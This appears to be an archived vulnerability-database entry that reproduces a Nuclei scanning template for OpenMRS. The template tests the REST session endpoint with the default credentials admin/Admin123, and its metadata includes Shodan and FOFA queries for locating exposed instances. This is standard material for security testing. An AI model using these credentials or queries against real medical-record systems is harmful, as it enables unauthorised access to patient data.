---
title: 'openmrs-default-login: OpenMRS - Default Login'
cve: ''
severity: 高危
type: ''
vendor: openmrs
product: openmrs
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openmrs/openmrs-default-login.yaml
biupoc_url: https://poc.biu.life/ti/XEW1fv5f8kjEVogIWBDWz8aZGL-JtPYG1Vbm9Mj8wFw1cRfbmjMIdz6ntcfa0x_GZk6MWfBVO5n21t1BPxI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openmrs/openmrs-default-login.yaml
---

# openmrs-default-login: OpenMRS - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XEW1fv5f8kjEVogIWBDWz8aZGL-JtPYG1Vbm9Mj8wFw1cRfbmjMIdz6ntcfa0x_GZk6MWfBVO5n21t1BPxI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：openmrs
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

OpenMRS sets the password of the built-in super user admin to Admin123 during the simple installation and in the official Docker images when no other password is configured. An attacker who logs in with these credentials gets System Developer privileges and can read and change patient records, encounters and observations, manage users and roles, and install modules.

## PoC

```yaml
id: openmrs-default-login

info:
  name: OpenMRS - Default Login
  author: s4e-io
  severity: high
  description: |
    OpenMRS sets the password of the built-in super user admin to Admin123 during the simple installation and in the official Docker images when no other password is configured. An attacker who logs in with these credentials gets System Developer privileges and can read and change patient records, encounters and observations, manage users and roles, and install modules.
  reference:
    - https://github.com/openmrs/openmrs-core/blob/2.8.10/web/src/main/java/org/openmrs/web/filter/initialization/InitializationWizardModel.java
    - https://github.com/openmrs/openmrs-core/blob/2.8.10/startup-init.sh
    - https://rest.openmrs.org/#authentication
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:openmrs:openmrs:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    verified: true
    vendor: openmrs
    product: openmrs
    shodan-query: http.html:"OpenMRS"
    fofa-query: body="OpenMRS"
  tags: openmrs,emr,healthcare,default-login

variables:
  username: "admin"
  password: "Admin123"

http:
  - raw:
      - |
        GET /openmrs/ws/rest/v1/session HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json
        Authorization: Basic {{base64(username + ':' + password)}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "json")'
          - 'contains_all(body, "\"authenticated\":true", "\"systemId\":\"admin\"")'
        condition: and
# digest: 4a0a00473045022100a2eff51da679673ffbb5f9a07ff0f1878b247db16ace739c5d58c9790e505e5802203543ca3310202732756427abe1b54dca4495cec67b0dc64e2aea0ad46de5669a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_openmrs-default-login-openmrs-default-login.yaml`](../../pocs/2026/2026_openmrs-default-login-openmrs-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openmrs/openmrs-default-login.yaml
